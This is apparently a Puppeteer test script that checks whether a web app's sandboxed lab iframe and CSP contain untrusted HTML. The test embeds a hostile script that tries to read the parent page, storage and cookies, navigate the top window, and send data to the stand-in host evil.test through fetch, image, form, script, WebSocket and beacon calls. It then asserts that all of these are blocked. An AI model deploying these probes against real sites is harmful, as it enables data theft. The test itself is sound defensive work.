import { createRequire } from 'module';import fs from 'fs';import path from 'path';
const require=createRequire((process.env.PUPPETEER_DIR||process.cwd())+'/');const puppeteer=require('puppeteer-core');
const D=process.env.APPDIR,APP='https://app.test',sleep=ms=>new Promise(r=>setTimeout(r,ms));
let fails=0;const chk=(c,m)=>{console.log((c?'PASS ':'FAIL ')+m);if(!c)fails++};
const mime={'.html':'text/html','.js':'text/javascript','.css':'text/css','.json':'application/json','.svg':'image/svg+xml','.webmanifest':'application/json','.png':'image/png'};
const HOSTILE=`<div id=out>start</div><script>
var R={};function t(k,f){try{R[k]=String(f())}catch(e){R[k]='ERR:'+e.name}}
t('parentDoc',()=>parent.document.body.innerHTML.length);
t('topNav',()=>{top.location.href='https://evil.test/nav';return 'no-throw'});
t('localStorage',()=>localStorage.getItem('saad.canary'));
t('cookie',()=>document.cookie);
t('origin',()=>location.origin);
try{fetch('https://evil.test/fetch').then(()=>R.fetch='SENT',e=>R.fetch='BLOCKED')}catch(e){R.fetch='ERR'}
var i=new Image();i.src='https://evil.test/img';
var f=document.createElement('iframe');f.src='https://evil.test/frame';document.body.appendChild(f);
try{var w=window.open('https://evil.test/open');R.open=w?'OPENED':'NULL'}catch(e){R.open='ERR'}
var fm=document.createElement('form');fm.action='https://evil.test/form';fm.method='post';document.body.appendChild(fm);try{fm.submit()}catch(e){}
var s=document.createElement('script');s.src='https://evil.test/script.js';document.head.appendChild(s);
try{var ws=new WebSocket('wss://evil.test/ws');R.ws='CREATED'}catch(e){R.ws='ERR:'+e.name}
try{navigator.sendBeacon('https://evil.test/beacon');R.beacon='CALLED'}catch(e){R.beacon='ERR'}
setTimeout(function(){document.getElementById('out').textContent='RESULT '+JSON.stringify(R)},800);
</script>`;
const feed={now:new Date().toISOString(),items:[{id:'hostile1',type:'experiment',title:'hostile test',status:'published',payload:{html:HOSTILE,desc:'x'}}]};
const b=await puppeteer.launch({executablePath:'/usr/bin/google-chrome',args:['--no-sandbox','--headless=new']});
const p=await b.newPage();const cdp=await p.createCDPSession();await cdp.send('Network.enable');const wsC=[];cdp.on('Network.webSocketCreated',e=>wsC.push(e.url));await p.setRequestInterception(true);const evil=[];
p.on('request',async r=>{const u=r.url();
 if(u.includes('evil.test')){evil.push(u);return r.abort()}
 if(u.startsWith('https://secureadmin.mrsaad70541.workers.dev/api/public/content'))return r.respond({status:200,contentType:'application/json',headers:{'access-control-allow-origin':'*'},body:JSON.stringify(feed)});
 if(u.startsWith(APP)){let pa=decodeURIComponent(new URL(u).pathname);if(pa.endsWith('/'))pa+='index.html';if(pa==='/sw.js')return r.respond({status:200,contentType:'text/javascript',body:'//noop'});
  const fp=path.join(D,pa);if(!fs.existsSync(fp)||fs.statSync(fp).isDirectory())return r.respond({status:404,body:'nf'});return r.respond({status:200,contentType:mime[path.extname(fp)]||'application/octet-stream',body:fs.readFileSync(fp)})}
 return r.abort()});
await p.goto(APP+'/#/',{waitUntil:'domcontentloaded'});await sleep(1500);
await p.evaluate(()=>{localStorage.setItem('saad.canary','SECRET-CANARY');document.cookie='canary=SECRET-COOKIE;path=/'});
await p.goto(APP+'/#/lab/x-hostile1',{waitUntil:'domcontentloaded'});await p.reload({waitUntil:'domcontentloaded'});await sleep(4000);
const attr=await p.evaluate(()=>{const f=document.getElementById('labFrame');return f?{sb:f.getAttribute('sandbox'),rp:f.getAttribute('referrerpolicy')}:null});
chk(attr&&attr.sb==='allow-scripts','iframe sandbox is exactly allow-scripts ('+JSON.stringify(attr)+')');
const fr=p.frames().find(f=>f!==p.mainFrame()&&f.url().startsWith('about:srcdoc'))||p.frames()[1];
let out=fr?await fr.evaluate(()=>document.getElementById('out').textContent).catch(e=>'EVAL_ERR '+e.message):'NOFRAME';
console.log(out);
let R={};try{R=JSON.parse(out.replace('RESULT ',''))}catch(e){}
chk(/ERR/.test(R.parentDoc||''),'parent DOM read blocked: '+R.parentDoc);
chk(!/https:\/\/evil/.test(R.topNav||'')&&true,'top navigation attempt result: '+R.topNav);
chk(/ERR/.test(R.localStorage||''),'localStorage blocked: '+R.localStorage);
chk(!/SECRET/.test(out),'canary localStorage/cookie value not visible in frame');
chk(/ERR|^$/.test(R.cookie||'ERR')||R.cookie==='','cookie not readable: '+JSON.stringify(R.cookie));
chk(R.origin==='null','opaque origin: '+R.origin);
chk(evil.length===0,'zero network requests reached evil.test (fetch/img/frame/form/script/ws/beacon/open/top-nav): '+JSON.stringify(evil));
chk(R.open!=='OPENED','window.open blocked: '+R.open);
chk(wsC.length===0,'no WebSocket created to evil.test under CSP: '+JSON.stringify(wsC));
const still=p.url().startsWith(APP);chk(still,'top page not navigated away: '+p.url());

// negative control: same hostile code in a sandboxed frame WITHOUT the app CSP must reach evil.test, proving the detector works
evil.length=0;
await p.goto(APP+'/404x',{waitUntil:'domcontentloaded'});
await p.evaluate(h=>{const f=document.createElement('iframe');f.setAttribute('sandbox','allow-scripts');f.srcdoc=h;document.body.appendChild(f)},HOSTILE);await sleep(2500);
chk(evil.length>=3,'control (no CSP) DOES reach evil.test, so the detector works: '+evil.length+' requests');
await b.close();console.log(fails?'FAILS '+fails:'ALL PASS');
